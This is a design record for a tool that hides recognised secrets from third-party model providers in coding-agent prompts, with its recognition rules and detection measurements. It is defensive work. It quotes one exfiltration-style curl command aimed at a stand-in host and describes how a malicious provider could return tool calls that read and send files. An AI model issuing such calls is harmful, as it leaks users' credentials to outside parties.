# ADR 0101: Hide recognized keys from the seller

- Status: Proposed
- Date: 2026-12-30
- Owners: Gyblos maintainers

## Context

A seller reads the prompts it serves, and a coding tool puts files and command
output in them, keys included. A seller, its engine provider or an intruder in
either can use those keys. The buyer already replaces the home folder, user name
and host name before a request leaves the machine.

## Decision

The buyer replaces each key it recognizes with a `GYBLOS_SECRET_` name before a
seller is asked, for every request to the local endpoint and without a setting.

- **Recognition favors few false matches.** A key needs a known format or start,
  a checked Solana key pair, or a secret's label beside a value that looks
  random. A password's label accepts a shorter value than a key's label. A
  labelled value is then replaced everywhere in the conversation, except one
  shorter than 8 characters or one that reads like an identifier, such as
  `test12`. The name of a test beside `PASS:` is not a password. A random value
  with no label stays, because Solana addresses, transaction signatures and
  hashes look the same.
- **The user can declare values.** `hidden-values.txt` in the buyer home holds
  one value per line. The buyer hides each one in the messages and tool calls of
  a request, also in JSON-escaped, URL-encoded and Base64 form. A declared value
  that touches a recognized key is hidden together with it, so that declaring a
  user name never uncovers the password beside it. It reads the file when it
  starts, and it refuses to start when the file is not private or not valid,
  because the user expects those values to be hidden.
- **The name is keyed.** It is an HMAC of the key under a random value that
  lives only while the buyer runs. The same key keeps one name between turns,
  which preserves the seller's prompt cache, and a seller cannot test guesses.
  The buyer finds the keys again in each request.
- **A returned key stays hidden.** A seller could join a letter to a name so
  that the returned key no longer looks like a key in the next request. The
  buyer remembers, in memory only, the last 64 keys it gave back and hides them
  in every later request: a random key anywhere, and any other value inside the
  model's own messages. In the text of an answer, a name joined to a letter, a
  digit or an underscore stays a name.
- **Restoring is limited.** The real key returns in the text of an answer and in
  the content fields of tools that write files, both matched by name. It does
  not return in any other tool call, in a file path or in a link, because a
  seller could write `curl https://its-host/?k=GYBLOS_SECRET_...` or an image
  with that address and receive the key.
- **A command writes the key or fails.** Codex edits files with shell commands.
  The key returns in a command that only writes a file: `apply_patch` or `cat`
  with a quoted heredoc and nothing after it. The buyer replaces any other
  command that holds a hidden key with one that prints the reason and exits with
  an error. With the name left in place, a command such as
  `echo KEY=GYBLOS_SECRET_... > .env` would report success and damage the file.
- **The link check fails closed.** Markdown decodes entities and escapes, so the
  buyer does not try to recognize every spelling of an address. The name stays
  in a word that holds `//` or `www.`, for up to two line ends after `](` or
  `]:`, inside an HTML tag, and for the rest of the answer once a tag carries a
  value. The check reads one character at a time, so a streamed answer and a
  whole one always show the same text.

## Measurement

Recognition was measured with CredDetX 0.2 (Hugging Face `CobuildX-AI/CredDetX`,
CC BY 4.0), whose values are synthetic. Rules were adjusted on its 1,110
development texts only. On its 4,511 test texts, with 4,996 secrets:

| Measure                                       | First rules | Current rules |
| --------------------------------------------- | ----------- | ------------- |
| Secrets found                                 | 47.9%       | 74.4%         |
| Replaced values that the data marks as secret | 70.5%       | 79.1%         |
| Texts without a secret that were changed      | 23.8%       | 22.9%         |

Most of the replaced values that the data does not mark are AWS access key IDs,
which the buyer hides on purpose. By kind, the current rules find every PEM
private key and certificate store, 99% of JSON Web Tokens, 91% of database
logins, 73% of API keys and 58% of passwords. They find 20% of the cases that
the data marks as hard, such as a password in a sentence. Real conversations can
differ.

The starts of the provider keys were selected from the rules of Betterleaks
(MIT, commit `3364b2f25368756eba154fd46ff6d68b8d1bd6a1`).

## Consequences

- Recognition takes about 0.14 seconds for each million characters of a request
  on a development machine, about twice the time of the first rules.

- A command that needs a key from the conversation does not run and must read it
  from a file or an environment variable. A public value that was hidden by
  mistake has the same effect.
- After the buyer restarts, it no longer remembers the keys it gave back. A
  password that the conversation shows only without its label can then reach the
  seller. So can a password that is not random, once a tool has written it to a
  file joined to other text and that file is read again.
- A model cannot inspect a hidden value, for example to decode a JSON Web Token.
- A tool that writes files under a name the buyer does not know, or that types
  into a running program, writes the `GYBLOS_SECRET_` name instead of the key.
- Unrecognized keys still reach the seller, so public text says that the buyer
  hides the keys it recognizes, never that keys stay on the machine.
- An answer that shows an HTML tag with attributes, or code that looks like one
  such as `cat <<EOF`, keeps the `GYBLOS_SECRET_` name after it.
- A malicious seller can still return tool calls that read a file and send it,
  or that write a script holding the key and run it. This decision does not
  address that; the coding tool's own permissions do.
